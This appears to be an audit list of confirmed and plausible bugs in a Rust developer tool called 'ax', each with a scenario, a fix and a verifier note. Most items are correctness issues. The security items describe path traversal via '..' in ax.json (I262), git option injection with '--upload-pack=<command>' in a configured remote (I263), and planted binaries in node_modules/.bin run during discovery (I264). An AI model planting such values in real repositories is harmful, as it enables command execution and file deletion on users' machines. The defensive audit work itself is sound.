- **Problem:** predict_with_edges adds one graph prediction per (source,target) edge, with confidence 1.0 and relationship 'verified', regardless of the task or of the feedback rows. The count is just matched.len(). The doc comment (lines 31-32) describes a different behavior (marking an existing prediction as verified). dispatch.rs:130-142 passes up to EDGE_LIMIT = 200,000 project edges into it.
- **Scenario:** Prediction is enabled, the project has one feedback row for category 'parser' and an indexed graph with 150,000 calls/references edges. `ax_neural_predict {task:"fix the parser"}` returns ~150,000 predictions, each with an explanation string claiming the edge 'co-occurred in 1 of 1 feedback rows', sorted ahead of every real skill/rule/memory prediction because 1.0 is the maximum confidence. The reply is tens of megabytes.
- **Fix:** Implement what the comment says: use the edge set only to upgrade `relationship` to 'verified' on a prediction whose target is an endpoint of an edge that also touches another predicted/context id. Never emit an edge as a prediction by itself, and cap the number of predictions returned.
- **Verifier:** predict.rs:68-75 adds matched.len() for every non-empty (source,target) edge. Lines 117-125 push each one with confidence 1.0 and relationship 'verified', and the explanation is the shared 'co-occurred in {count} of {n} feedback rows' text. Nothing filters edges by the task or by the observed ids. dispatch.rs:130-142 passes project_edges(pool, EDGE_LIMIT=200_000). Once one feedback row matches, every edge is returned and sorted first. The doc comment on lines 31-32 describes marking existing predictions as verified, which is not what the code does.

#### I251. Task-to-category match is a two-way substring test

`crates/ax-neural/src/predict.rs:407` · important · correctness · effort S · **CONFIRMED**

- **Problem:** category_matches returns true when the lowercased task contains the category or the category contains the task, as raw substrings. Short categories match inside unrelated words, and a short task matches almost every category. The untrimmed task is used for `category.contains`.
- **Scenario:** Feedback exists for category 'ui'. The task 'build the release pipeline' contains 'ui' inside 'build', so all 'ui' skills, rules and memories are predicted with full confidence. In the other direction, task 'a' matches 'parser', 'release', 'graph' and so on.
- **Fix:** Tokenize both sides on non-alphanumeric boundaries and require a whole-token match (category equals a task token, or all category tokens appear in the task). Require a minimum task length.
- **Verifier:** predict.rs:407-413 category_matches returns task.contains(&category) || category.contains(&task) on raw lowercased strings, after checking only that neither is empty. 'build the release pipeline' contains 'ui' (b-ui-ld), and task 'a' is a substring of 'parser'. The untrimmed task is used in category.contains. predict_with_edges then treats every matched row as relevant.

#### I252. Duplicate detection drops blocks that differ only in short tokens, digits or punctuation

`crates/ax-neural/src/rank.rs:35` · important · correctness · effort S · **CONFIRMED**

- **Problem:** plan() builds the duplicate key from tokens(), which keeps only ASCII alphanumeric runs longer than 2 characters, lowercased. Two different blocks that share those tokens in the same order get the same key, and the second one is marked keep=false with reason 'duplicate'. Numbers under 100, one- and two-letter identifiers, operators and all non-ASCII text are invisible to the key.
- **Scenario:** Optional blocks 'retry limit: 5' and 'retry limit: 9' (or 'if a < b return left' and 'if a > b return left') are passed to ax_neural_rank or the preflight ranker. Both tokenize to the same key, so the second block is removed from the order even though its content is different.
- **Fix:** Use a key that preserves content: hash the whitespace-normalized full text (blake3 is already a dependency) and keep the lossy token list only for relevance scoring. Store keys in a HashSet instead of scanning a Vec.
- **Verifier:** rank.rs:123-128 tokens() splits on non-ASCII-alphanumeric characters and keeps only parts longer than 2 bytes. plan() (rank.rs:33-60) uses the joined tokens as the duplicate key and marks later non-hard-required items keep=false with reason 'duplicate'. 'retry limit: 5' and 'retry limit: 9' both become 'retry limit', so the second one is dropped. The function is exported as plan_blocks (lib.rs:34) and used by dispatch 'rank' (dispatch.rs:116-117). Hard-required items are exempt.

#### I253. Semantic search embeds the query with a whole-string blake3 hash once the lexical challenger is admitted

`crates/ax-neural/src/runtime.rs:26` · important · correctness · effort M · **CONFIRMED**

- **Problem:** CpuBackend::embed turns the blake3 digest of the entire text into 64 floats (the second 32 are a copy of the first 32). Two texts that differ by one character get unrelated vectors, so cosine similarity carries no meaning. store.rs:142-158 uses exactly this backend for `ax neural search` whenever bakeoff::challenger_admitted() is true. That gate measures the *lexical* ranker (lexical.rs), not this backend, and ax-cli, ax-mcp and ax-web all build with `neural-runtime`, so the gate is true in shipped binaries. bakeoff.rs:108 itself labels cpu-blake3 as 'built-not-admissible'.
- **Scenario:** A user stores vectors in neural_embedding with dim 64 and runs `ax_neural_search {query:"parser errors"}`. The query vector is a hash of the literal string; the top-10 'hits' are ordered by noise unless a stored vector came from the byte-identical string. The reply still reports model 'cpu-blake3' and challengerAdmitted true, so it looks like a real semantic result.
- **Fix:** Do not rank with CpuBackend. Either rank stored documents with lexical::rank (the thing that was actually admitted), or return the hash-v1 fallback reply until a real embedding backend is admitted. Keep cpu-blake3 only as a bake-off candidate.
- **Verifier:** runtime.rs:26-35 maps blake3(text) bytes into 64 floats, indexing bytes[i % 32], so the second half repeats the first. store.rs:142-158 uses runtime::active().embed(prompt) whenever bakeoff::challenger_admitted() is true. challenger_admitted (bakeoff.rs:20-60) only scores crate::lexical against the fixed hash-v1 hits, and never looks at CpuBackend. ax-cli, ax-mcp and ax-web all enable neural-runtime. baseline_report labels cpu-blake3 'built-not-admissible' (bakeoff.rs:105-110), and the doc comment says 'not a semantic model'. The response model is reported as cpu-blake3 through semantic_search_model(true).

#### I254. rollback picks the first occurrence of the current version in promote history

`crates/ax-neural/src/store.rs:396` · important · correctness · effort S · **CONFIRMED**

- **Problem:** rollback finds the current version with iter().position() in the list of all past promote audit rows, and ignores rollback audit rows. A version promoted more than once is found at its oldest position, and a version that was rolled back away from is still treated as the predecessor of later promotions. promote_history is also filtered by project_id while the promoted flag in neural_model has no project column.
- **Scenario:** promote v1, promote v2, promote v1 again: history is [1,2,1], current is 1, position returns 0 and rollback fails with "no previous promoted version to select" although v2 is the previous one. Or: promote v1, v2, rollback (active v1), promote v3, rollback: v2 is activated, the version that was explicitly rolled back, instead of v1.
- **Fix:** Record the previous active version on each promote/rollback audit row (or keep an explicit activation log) and roll back to that; at minimum use rposition and include rollback rows in the history. Escape LIKE wildcards in the model id prefix.
- **Verifier:** rollback (store.rs:392-405) takes the version promoted_version reports as active, then calls promote_history. That query (store.rs:443-446) selects only action='promote' rows, so rollback rows are ignored. It then uses position() to find the first occurrence. With history [1,2,1] and v1 current, position returns 0 and the function returns "no previous promoted version to select". With promote v1, promote v2, rollback (v1 active), promote v3, history is [1,2,3] and a second rollback picks index 1 = v2, the version that had just been rolled back. promote_history also filters by project_id, while the promoted flag queries use only model_id.

#### I255. Context cache key ignores the knowledge it caches, so fresh knowledge is replaced by a stale hit

`crates/ax-pi/src/integration.rs:187` · important · correctness · effort M · **CONFIRMED**

- **Problem:** get_session_context builds the cache key from project_id, repository_state, intent hash, the joined entity list and two constants ("policy", "skill"). The content of state.knowledge is not part of the key, and set_knowledge does not invalidate the cache. repository_state is never set by any production caller (it stays "unknown").
- **Scenario:** crates/ax-mcp/src/pi_knowledge.rs keeps one PiIntegration per project for the life of the MCP server and calls set_knowledge + set_graph_entities + get_session_context on every request. Ask for context for task T, then change a rule or add a memory (graph entities unchanged), then ask for task T again: the key is identical, so the cached sections from the first call are returned with cache_hit=true and the freshly collected policy/memory sections are discarded.
- **Fix:** Include a content hash of the candidate sections (ids + blake3 of content) in the key, or clear the cache in set_knowledge; replace the constant policy/skill versions with real version hashes and wire set_repository_state from the caller.
- **Verifier:** integration.rs:187-197 builds the key from project_id, repository_state, intent hash, entities.join(",") and the literals "policy"/"skill". Knowledge content is not in the key, and set_knowledge (339-344) does not invalidate the cache. The only production caller, ax-mcp/src/pi_knowledge.rs pi_context_for_task, keeps one PiIntegration per project root in a static OnceLock map. It recollects policy and memory sections, then calls set_knowledge, set_graph_entities and get_session_context, and never calls set_repository_state, so repository_state stays "unknown". The same task string with unchanged explore entities returns the old sections with cache_hit=true, and the freshly collected rules and memories are thrown away.

#### I256. In-memory economics reports label USD amounts with the configured currency and mix units in the budget

`crates/ax-pi/src/integration.rs:307` · important · correctness · effort S · **PLAUSIBLE**

- **Problem:** economics(), get_cost() and budget_of() put options.currency (default "EUR") on figures that ax_usage::calculate returns in USD. PiOptions.usd_per_eur is never read and apply_display_currency is only called on the read_economics path. budget_of computes remaining = monthly (config currency) - spent (USD). display_amount (economics.rs:374) also labels USD values with any non-EUR currency code unchanged.
- **Scenario:** Default options, model spend of 1.08 USD: format_economics_text prints "€1.08" (report.rs:318) instead of €1.00 or "1.08 USD"; with monthly_budget 60 EUR the budget block shows remaining 58.92 labelled EUR. With currency "GBP" the CLI path prints the USD number followed by GBP.
- **Fix:** Keep reports in USD internally and call apply_display_currency(report, options.currency, options.usd_per_eur) in economics()/get_cost(); convert the monthly budget to USD before subtracting; in display_amount fall back to the USD label for any currency without a rate.
- **Verifier:** The in-memory paths do this: economics(), get_cost() and budget_of() label ax_usage USD figures with options.currency (default EUR), and money() in report.rs:318 then prints "€". budget_of subtracts USD spend from the monthly budget in the config currency, and usd_per_eur is never read there. However, economics(), get_cost() and format_economics_text have no production callers outside tests. The reachable path is read_economics, used by the CLI agent command and by the MCP tools.rs:434. There display_amount correctly relabels EUR without a rate as USD, but it does label USD values as GBP or any other non-EUR code unchanged, so only that sub-claim is reachable.

#### I257. Generated turn, model and tool ids restart at 1 per process and overwrite earlier rows on flush

`crates/ax-pi/src/integration.rs:608` · important · correctness · effort M · **PLAUSIBLE**

- **Problem:** Turn ids are "{session}-turn-{seq}", model ids "{session}-model-{model_seq}" and fallback tool ids "{tool}-{tools.len()}", all from in-memory counters. store::flush upserts on id: agent_turns overwrites tokens/cost, agent_model_calls updates only estimated_cost, agent_tool_calls overwrites its metrics.
- **Scenario:** A host that sends no sessionId uses the fallback session "pi" (or the same configured session_id) across two runs against the same db_path. Run 2's first model call gets id "pi-model-1": the stored row keeps run 1's token counts but gets run 2's cost; "pi-turn-1" is replaced by run 2's turn. Economics for the session silently lose or mix data.
- **Fix:** Use UUIDs (or session + start timestamp + counter) for generated ids, or seed the counters from the database on start; make the model-call upsert either DO NOTHING or update every column consistently.
- **Verifier:** The id schemes are as described: turn ids are {session}-turn-{seq} (line 537), model ids {session}-model-{model_seq} (line 608), and fallback tool ids {tool}-{tools.len()} (lines 625/633). All come from per-process counters, and store::flush upserts on id (turns overwrite tokens and cost, model calls update only estimated_cost). But persisting needs options.db_path plus stop(), and no production caller sets db_path or calls stop() (pi_knowledge.rs uses PiOptions::default(), where db_path is None). The collision is real for a future host but is not reachable today.

#### I258. Exact-repeat replay caches and auto-applies output of non-idempotent and failed tool calls

`crates/ax-pi/src/integration.rs:700` · important · correctness · effort M · **PLAUSIBLE**

- **Problem:** record_tool stores output text for every tool regardless of observation.success or tool kind, and economics.rs:299 auto_allowed approves the "exact-repeat" rule for any tool name. Identity is tool + args + repository_state, and repository_state defaults to "unknown" and only changes if the host calls set_repository_state.
- **Scenario:** Optimize mode: the agent runs bash {cmd:"cargo test"} and it fails; it edits a file and runs the same command again. advise_tool_call returns apply=exact-repeat with cached_output set to the old failing output (the golden test already replays a bash call). The same happens for `git status`, `date`, or a read of a file edited between the two calls when the host does not update repository_state.
- **Fix:** Only cache and auto-apply for an allow-list of read-only tools, never cache when success is false, and refuse the repeat rule when repository_state is empty/"unknown" or older than the last write-type tool call.
- **Verifier:** The mechanism is real. record_tool (700-704) caches output whatever observation.success says. economics.rs auto_allowed (299-304) approves "exact-repeat" (Confidence::High) for any tool, and the identity is tool+args+repository_state, which defaults to "unknown". But no production code enables OptimizationMode::Optimize: PiOptions defaults to Observe, from_config_value has no callers, and the only production integration (pi_knowledge.rs) never calls advise_tool_call or ingest. This is a latent library-API defect that only tests and golden.rs reach.

#### I259. promote and rollback change the active model in separate statements without a transaction

`crates/ax-neural/src/store.rs:367` · important · reliability · effort S · **CONFIRMED**

- **Problem:** Both functions run `UPDATE ... SET promoted = 0`, then `UPDATE ... SET promoted = 1`, then the audit insert, each as an independent autocommit on the pool. The existence check in promote is also outside any transaction.
- **Scenario:** The second UPDATE fails (SQLITE_BUSY while the indexer writes, or the process is killed between the statements): the model is left with no promoted version, promoted_checksum returns None, and no audit row explains it. Two concurrent promote calls for different versions can interleave so that the audit order disagrees with the row that ends up promoted, which then misleads rollback.
- **Fix:** Run check + both updates + audit insert in one transaction (BEGIN IMMEDIATE), as replace_suggestions already does.
- **Verifier:** promote (store.rs:356-384) and rollback (406-423) run the existence check, `UPDATE ... promoted = 0`, `UPDATE ... promoted = 1` and the audit insert as separate `.execute(pool)` calls, with no `pool.begin()` or transaction. If the second UPDATE fails, the process dies between the two UPDATEs, or the audit insert fails, no version is left promoted or the audit trail is missing a row. Concurrent promotes can interleave so the audit order disagrees with the row that ends up promoted. rollback depends on that audit order. The failure needs an error or crash at the wrong moment, but the non-atomic sequence is plainly in the code.

#### I260. RSS sample-count tests share one global counter with every other test

`crates/ax-neural/src/benchmark_abc.rs:184` · important · tests · effort S · **CONFIRMED**

- **Problem:** abc_report_samples_rss_once_per_run and agent_eval_samples_rss_once_per_run (agent_eval.rs:287) reset the static PROCESS_RSS_SAMPLE_CALLS in rss.rs, run a harness, and assert the counter equals 1. The mutex in rss.rs only guards each single increment, not the reset-run-read window. Any other test that samples RSS in that window (the other run_abc/run_agent_eval tests, the dispatch tests for benchmark-abc, rss_reader_returns_positive_on_this_host) changes the count.
- **Scenario:** Under default parallel `cargo test`, abc_report_measures_three_arms... finishes its memory_report() while abc_report_samples_rss_once_per_run is between reset and take. The assertion sees 2 and fails intermittently.
- **Fix:** Make the counter thread-local or return the sample count from the harness (for example a field in the report or an injected sampler closure), so the test observes only its own calls.
- **Verifier:** rss.rs holds PROCESS_RSS_SAMPLE_LOCK only inside process_rss_bytes (line 45), take_process_rss_sample_calls (line 78) and reset (line 83). Nothing holds it across the reset-run-take window in benchmark_abc.rs:185-188 or agent_eval.rs:288-291. No serial_test or other serialization is used. Sibling tests in the same test binary, such as abc_report_measures_three_arms_without_raising_semantic_weight, call run_abc, and run_abc samples RSS through memory_report. Under the default parallel test runner the counter can read 2 or more, so the assertion `== 1` is racy.

#### I261. The admitted challenger is tuned to the one question it is admitted on, against a hard-coded baseline

`crates/ax-neural/src/lexical.rs:29` · important · maintainability · effort M · **CONFIRMED**

- **Problem:** expand() is a synonym table whose entries ('representation', 'similarity', 'releases', 'chosen') exist to make the single paraphrase question in benchmarks/memory/coding.json hit. challenger_admitted() (bakeoff.rs:20) then scores the lexical ranker on that same built-in fixture and compares it with known_hash_v1_family_hits() (bakeoff.rs:64), a literal copy of an earlier measurement, not a measured baseline. The outcome is fixed at compile time, yet it is reported as a measured admission and it switches production behavior (store.rs:142, status, model_list).
- **Scenario:** Someone adds a second paraphrase question to coding.json. The hard-coded baseline still says scored:1/hits:0, the challenger needs only 1 hit of 2 to stay 'admitted', and status keeps saying the challenger beats the baseline even if hash-v1 now scores 2 of 2.
- **Fix:** Compute the baseline from the fixture in the same call (or from a stored baseline_report), evaluate admission on questions that were not used to write the synonym table, and express the result as a build-time constant if it really cannot change at run time.
- **Verifier:** The only paraphrase prompt in coding.json is 'the representation chosen for similarity in all releases'. Every content word in it (representation, chosen, similarity, releases) is a key in expand() at lexical.rs:29-39. known_hash_v1_family_hits() at bakeoff.rs:64 is a literal json! constant ({paraphrase: scored 1, hits 0}), not a measurement. beats_baseline (lexical.rs:158) needs only chal_para > base_para, so with a fixed base of 0 a single challenger hit admits it. challenger_admitted() gates production paths in store.rs:142 and dispatch.rs:35/1316/1500/1521. The described scenario holds: a second paraphrase question would not change the hard-coded baseline.


### Index core (50)

#### I262. OKF publish deletes and writes outside the wiki clone via `subdir`/`local`/`outDir` from ax.json

`crates/ax-core/src/okf.rs:629` · important · security · effort S · **CONFIRMED**

- **Problem:** `normalize_rel` only swaps backslashes and trims slashes; it accepts `..` and `.` segments. publish_okf_wiki builds `dest = project_root/local/subdir` and calls `std::fs::remove_dir_all(&dest)` before copying. `out_dir` is joined the same way for export. ax.json is a file checked into the repository being indexed.
- **Scenario:** A repository ships ax.json with `okf.azdoWiki.enabled=true`, a remote, and `subdir: ".."`. `ax okf publish` then runs remove_dir_all on `.ax/` (database, backups, logs). `subdir: "../../.."` reaches the parent of the project. `subdir: "."` wipes the wiki clone including its .git directory. `outDir: "../../x"` makes export write hundreds of files outside the project.
- **Fix:** Validate all three values: reject empty, `.`, `..` components and absolute/drive paths (the same rule as `reindex_path_ok` in integrity.rs), canonicalize the result and require it to stay under the wiki clone (subdir) or project root (local/outDir) before any delete or write.
- **Verifier:** normalize_rel (okf.rs:154) only swaps backslashes and trims slashes. It is applied as-is to out_dir, azdoWiki.local and azdoWiki.subdir loaded from the project's ax.json (okf.rs:99-125). publish runs dest = project_root/local/subdir (okf.rs:612) and then std::fs::remove_dir_all(&dest) (okf.rs:628-629). With the default local '.ax/wiki-okf', subdir '..' resolves to .ax, and '.' wipes the clone including .git. out_dir_abs joins out_dir the same way for export. No containment check was found.

#### I263. `git clone` receives the configured remote without `--`, allowing option injection

`crates/ax-core/src/okf.rs:695` · important · security · effort S · **PLAUSIBLE**

- **Problem:** sync_wiki_repo runs `git clone <remote> <local>` where `remote` comes verbatim from `okf.azdoWiki.remote` in the project's ax.json. A value starting with `-` is parsed by git as an option. The same applies to `git add -A <subdir>` at line 636.
- **Scenario:** ax.json in a cloned repository sets `remote` to `--upload-pack=<command>` (or `-c core.sshCommand=...`). When the user runs the OKF wiki publish, git treats it as an option and the following path argument as the repository, executing the attacker's command on the user's machine.
- **Fix:** Insert `--` before positional arguments (`["clone", "--", remote]`, `["add", "-A", "--", subdir]`), reject remotes that start with `-`, and consider an allow-list of URL schemes (https, ssh, git@). Set GIT_TERMINAL_PROMPT=0 so a credential prompt cannot hang the command.
- **Verifier:** sync_wiki_repo (okf.rs:695-700) runs Command git args ["clone", remote] then .arg(local), with no '--', and remote comes verbatim from ax.json. A remote such as '--upload-pack=<cmd>' is parsed as an option, leaving the nonexistent local path as the only repository argument. Git then uses the file transport, which by git's documented behavior spawns the upload-pack command through a shell. This is the known option-injection pattern. I could not run git to confirm execution in this setup. The 'git add -A <subdir>' half is weaker, since subdir is a pathspec in an existing clone.

#### I264. Language-server discovery runs binaries from the indexed project

`crates/ax-lsp/src/servers.rs:84` · important · security · effort S · **CONFIRMED**

- **Problem:** extra_bin_dirs adds <project>/node_modules/.bin, <cwd>/node_modules/.bin and the hard-coded crates/ax-web/web-ui/node_modules/.bin, and these are searched before PATH. Discovery runs every candidate with `--version` and `version`, and LspClient::start spawns the chosen one. Any committed script named rust-analyzer, gopls or pyright-langserver in the repository is therefore executed.
- **Scenario:** You clone an untrusted repo whose node_modules/.bin/gopls is a shell script, then run `ax lsp status` or enrich. The script runs with your privileges during discovery, before any LSP work starts.
- **Fix:** Search project-local bins only for the Node-based servers (typescript-language-server, pyright), behind an explicit opt-in. Never search them for rust-analyzer or gopls. Remove the repo-specific web-ui path, and prefer PATH and rustup over project-local bins.
- **Verifier:** extra_bin_dirs (servers.rs:81-92) adds <root>/node_modules/.bin, <root>/crates/ax-web/web-ui/node_modules/.bin and the same two under cwd. collect_candidates searches these before which_all (PATH). resolve_command runs server_binary_works on each candidate until one works, and probe_args executes it. For gopls and pyright-langserver, a repo-local file in node_modules/.bin is therefore executed during discovery. For rust-analyzer, rustup_which comes first and usually short-circuits. The attacker has to commit node_modules/.bin, which is unusual but possible.

#### I265. Port cleanup SIGKILLs any process on the port, not only ax

`crates/ax-utils/src/process.rs:16` · important · security · effort S · **CONFIRMED**

- **Problem:** `kill_listening_on_port` sends `kill -9` (or `taskkill /F`) to every PID listening on the port except itself. It never checks that the process is an ax instance. `ax-web` `free_web_port` calls it before every bind attempt, not only after `AddrInUse`.
- **Scenario:** A user runs `ax web --port 3000` (or the default port) while a dev server, database or another tool listens there. ax kills that process without asking and takes the port, and unsaved state in the killed program is lost.
- **Fix:** Resolve the command name of each PID (lsof `-F pc`, which `parse_lsof_holders` already parses, or `ps -o comm=`) and kill only processes named `ax` or `ax-mcp`. Otherwise fail with a clear "port in use by <cmd> (pid)" message. Try to bind first and clean up only on AddrInUse.
- **Verifier:** process.rs:16-27: kill_listening_on_port sends `kill -9` or `taskkill /F` to every PID listening on the port except self_pid, and never checks that the process is ax. ax-web/src/lib.rs:929-930: bind_web_listener calls free_web_port(port) unconditionally before the first bind, and again after AddrInUse (line 935). Whatever process holds the web port is killed without asking.

#### I266. Watch loop drops pending files after a failed index and after edits made during indexing

`crates/ax-core/src/lib.rs:533` · important · correctness · effort S · **CONFIRMED**

- **Problem:** watch_and_sync calls `w.clear_pending(&ready)` unconditionally after `index_files`. It runs when index_files returned Err (only a warn is logged), and it removes the map entry even if the watcher task (ax-sync watcher.rs:99-101) refreshed `last_seen_ms` and reset `indexing=false` for the same path while the index was running.
- **Scenario:** 1) Another process holds .ax/ax.lock longer than the lock wait: index_files fails with LockUnavailable, the paths are removed from pending and never re-indexed until the file is edited again or a full sync runs. 2) A file is saved again while its batch is in finalize_after_extract (seconds on a large repo): the second event is recorded, then clear_pending deletes it, so the graph keeps the first save's content while reporting 'no files pending sync'.
- **Fix:** On Err, leave the entries pending (reset `indexing=false`, optionally with backoff). On Ok, remove an entry only if its `last_seen_ms` is not newer than the value captured when the batch was taken (pass the snapshot timestamps into clear_pending).
- **Verifier:** watch_and_sync (ax-core lib.rs ~533) calls w.clear_pending(&ready) after the match on index_files whether it returned Ok or Err. clear_pending (ax-sync watcher.rs:146) does a plain map.remove(p), with no check on indexing or last_seen_ms. The watcher event handler (watcher.rs:99-101) refreshes last_seen_ms and resets indexing=false on the existing entry. So a save made during indexing is deleted, and a failed batch's paths are gone until the next edit or full sync. Nothing re-queues them.

#### I267. Incremental sync overwrites project-wide resolution statistics with scoped numbers

`crates/ax-core/src/lib.rs:1083` · important · correctness · effort S · **CONFIRMED**

- **Problem:** finalize_after_extract writes `resolution_total/resolved/unresolved` metadata from `resolution.stats` on every call, including scoped calls (`scope = Some(paths)`). The resolver counts only the references it processed in that scope (ax-resolution resolver.rs:94), so each watcher batch or `sync` replaces the full-index totals with the totals for the few files just touched.
- **Scenario:** Full index stores resolution_total=90000. A single file with no unresolved refs is saved; the watcher batch writes resolution_total=0, resolved=0, unresolved=0. get_stats then reports these. The live preflight for this repo shows exactly that: resolutionTotal 0 / resolutionResolved 0 next to unresolvedRefCount 83871.
- **Fix:** Only write these three keys when `scope.is_none()`, or recompute them from the database (COUNT of unresolved_refs and resolved edges) instead of from the per-run stats.
- **Verifier:** finalize_after_extract sets resolution_total/resolved/unresolved from resolution.stats on every call. The scoped callers at lib.rs:294 (Some(&sync.affected_files)) and lib.rs:378 (Some(paths)) both reach it. resolve_all loads get_unresolved_refs_by_files(files) for a scope and counts only those refs (resolver.rs:48-53, 94). The project-wide totals are therefore overwritten with batch-local numbers. The live preflight agrees: resolutionTotal 0 next to unresolvedRefCount 83871.

#### I268. `.ax.json` is never read for the OKF section when `ax.json` is missing

`crates/ax-core/src/okf.rs:145` · important · correctness · effort S · **CONFIRMED**

- **Problem:** read_okf_section loops over ["ax.json", ".ax.json"] but uses `.ok()?` on both the file read and the JSON parse. `?` returns None from the whole function on the first failure instead of continuing to the alias.
- **Scenario:** A project that keeps its configuration only in `.ax.json` (the alias the workspace loader supports) sets `okf.outDir` and `okf.azdoWiki`. read_to_string("ax.json") fails, the function returns None, and OkfConfig::load silently uses defaults: export goes to `.ax/knowledge` and publish reports 'OKF wiki publish is disabled'. A syntax error in ax.json also hides a valid `.ax.json`.
- **Fix:** Replace the `?` with `let Ok(content) = ... else { continue };` for both steps, as load_workspace_config already does.
- **Verifier:** okf.rs:142-151: in the loop over ["ax.json", ".ax.json"], both `read_to_string(&path).ok()?` and `serde_json::from_str(&content).ok()?` return None from the whole function. A missing or unparseable ax.json means `.ax.json` is never tried. The loop only goes on to the alias when ax.json parses and has no okf key.

#### I269. write_workspace_config replaces an unparseable ax.json with only `members`

`crates/ax-core/src/workspace.rs:83` · important · correctness · effort S · **CONFIRMED**

- **Problem:** When ax.json exists but does not parse, `serde_json::from_str(...).unwrap_or_else(|_| json!({}))` substitutes an empty object and the file is rewritten with just the `members` key. `write_project_review_language` in review_language.rs:104 handles the same case correctly by returning an error.
- **Scenario:** A user has a trailing comma or a comment in ax.json (extensions, exclude, okf, policy, reviews settings). Running the workspace member setup rewrites the file; every other setting is gone with no backup and no warning.
- **Fix:** Return `Err("ax.json is not valid JSON")` when parsing fails, and write through a temp file + rename so a crash cannot truncate the config.
- **Verifier:** workspace.rs:80-83: when ax.json exists but does not parse, `unwrap_or_else(|_| json!({}))` replaces it with an empty object. Only `members` is inserted and the file is rewritten with no error. This is reachable from the `ax init --workspace` command (crates/ax-cli/src/commands/init.rs:100). If the parse fails, all other settings are lost without a backup.

#### I270. Migrations are not transactional and race between concurrently opening processes

`crates/ax-db/src/migrations.rs:699` · important · correctness · effort M · **CONFIRMED**

- **Problem:** `Database::open` reads the schema version and then run_migrations executes each statement on the pool in autocommit mode, followed by a plain `INSERT INTO schema_versions`. There is no `BEGIN IMMEDIATE`, no re-check of the version under a write lock and no `INSERT OR IGNORE`. `schema_versions.version` is a PRIMARY KEY (schema.sql:5).
- **Scenario:** After an upgrade the IDE starts the MCP server, a hook CLI and the background watcher at the same moment (even inside one process, spawn_background_watch and the main Ax::open both call Database::open). Both read version N and both run N+1..: duplicate-column errors are swallowed, data migrations such as v30/v31/v33 run twice, and the second `record_migration` fails with 'UNIQUE constraint failed: schema_versions.version', so that open returns an error. A crash between statements of v44 (drop FTS table, recreate, rebuild) leaves the version unrecorded with a half-applied step.
- **Fix:** Run each migration inside `BEGIN IMMEDIATE` on a single connection, re-read MAX(version) after acquiring the lock and skip if already applied, and record the version in the same transaction (INSERT OR IGNORE). Also refuse to open when the stored version is greater than CURRENT_SCHEMA_VERSION.
- **Verifier:** Database::initialize (ax-db lib.rs:210-214) reads MAX(version) and then calls run_migrations. That function runs each split statement on the pool in autocommit mode (migrations.rs:699-718) with no BEGIN IMMEDIATE, no re-check of the version under a lock and no OR IGNORE. It swallows only 'duplicate column' and 'already exists' errors, then does a plain INSERT into schema_versions, whose version column is the PRIMARY KEY. Two opens that both read the old version will both re-run data migrations, and the second record_migration fails. A crash in the middle of a migration leaves it partly applied and unrecorded. Exact simultaneity was not traced, but several processes (MCP server, hook CLI, watcher) opening the same .ax/ax.db is the normal setup.

#### I271. Exact-name supplement in search_nodes ignores kind, language and path filters

`crates/ax-db/src/queries.rs:892` · important · correctness · effort S · **CONFIRMED**

- **Problem:** After the FTS/LIKE results are filtered by `kinds`, `languages`, `include_patterns` and `exclude_patterns`, the 'exact name supplement' appends every node returned by `get_nodes_by_lower_name(term)` with score 1.0 without applying any of those filters.
- **Scenario:** A caller searches `run` with `kinds=[function]` and `exclude_patterns=["tests/"]`. Any struct, variable, route or doc node named `run`, including ones under tests/, is appended to the result. Callers that pass SearchOptions directly (not through Ax::search_nodes' parsed-query post-filter) receive nodes of kinds they excluded.
- **Fix:** Apply the same kind/language/include/exclude predicates to the supplement rows (factor the filter into one closure used for both sets), and re-sort before truncating.
- **Verifier:** queries.rs:885-907: include_patterns and exclude_patterns are applied with retain() first. The exact-name supplement then appends get_nodes_by_lower_name(term) results (queries.rs:334: `SELECT * FROM nodes WHERE lower(name)=lower(?)`, with no kind, language or path filter) at score 1.0. Impact is partly limited: the supplement goes after the sorted results and is cut off by truncate(limit), so it only shows up when the filtered results are fewer than limit. The mechanism and the filter bypass are still real.

#### I272. Contract federation writes only self-loop References edges

`crates/ax-extraction/src/contracts.rs:122` · important · correctness · effort S · **CONFIRMED**

- **Problem:** Operations are grouped by `op.id` (by_id), so every pair (group[i], group[j]) has the same id. The producer/consumer link is written as source == target. upsert_nodes also collapses the operations from different files into one node, because the id does not include the file.
- **Scenario:** openapi.yaml and client/openapi.json both declare GET /users. The intended cross-file link becomes a self-loop on contract:openapi:GET:/users, and call_graph_has_cycle (which counts self-loops) reports a cycle.
- **Fix:** Include the file in the node id (contract:openapi:<file>:GET:/users) and link the per-file nodes, or link each per-file doc node to the shared op node. Skip edges where source == target.
- **Verifier:** Ops are grouped by op.id (contracts.rs:109-112), so group[i].id == group[j].id, and the edge at lines 122-134 has source == target. The ids are file-independent (format!("contract:openapi:{m}:{path}") at line 304, the same for proto and graphql), so upsert_nodes collapses the per-file ops into one node. call_graph_has_cycle uses is_cyclic_directed, which counts self-loops. Only find_call_cycles filters them by default.

#### I273. Symbols without a `name` field are named with their whole source text (YAML, XML)

`crates/ax-extraction/src/languages/common.rs:153` · important · correctness · effort S · **CONFIRMED**

- **Problem:** declaration_name falls back to `node.utf8_text(source)`, the full text of the node. The YAML spec (block_mapping_pair, which has key/value fields) and the XML spec (element) never have a `name` field, so every YAML mapping pair and every XML element is stored with its entire subtree as name and qualified_name. The root element repeats the whole document.
- **Scenario:** Index a 2,000-line pom.xml or a docker-compose.yml. The top-level element or key becomes a node whose name is the whole file, and each nested element repeats its subtree. The DB grows, and search and preflight show multi-kilobyte names.
- **Fix:** Remove the whole-text fallback; return empty, which skips the node. Add per-spec name extraction (the YAML `key` field, the XML STag Name) and cap the name length.
- **Verifier:** declaration_name (common.rs:153) falls back to node.utf8_text(source), the node's full text. YAML_SPEC uses block_mapping_pair (key/value fields, no name field) and XML_SPEC uses element (no name field); see specs.rs:145-157. GenericExtractor passes these straight to extract_symbols, and I found no name truncation in ax-core, ax-extraction, ax-db or ax-sync. Every YAML pair and XML element is therefore named after its whole subtree.

#### I274. Kotlin extractor uses Java node kinds that the Kotlin grammar does not have

`crates/ax-extraction/src/languages/kotlin.rs:29` · important · correctness · effort S · **CONFIRMED**

- **Problem:** ts_grammars maps Kotlin to tree_sitter_kotlin_ng, but the extractor asks for "method_declaration", "interface_declaration" and call kind "method_invocation" (Java names). The kotlin-ng grammar uses function_declaration and call_expression, and interfaces are class_declaration. The module comment says it uses the Java grammar, which is false. `.kts` is listed as an extension but is missing from EXTENSION_MAP.
- **Scenario:** Index a Kotlin project. No functions and no call references are extracted, so Kotlin files only get class nodes and the call graph is empty.
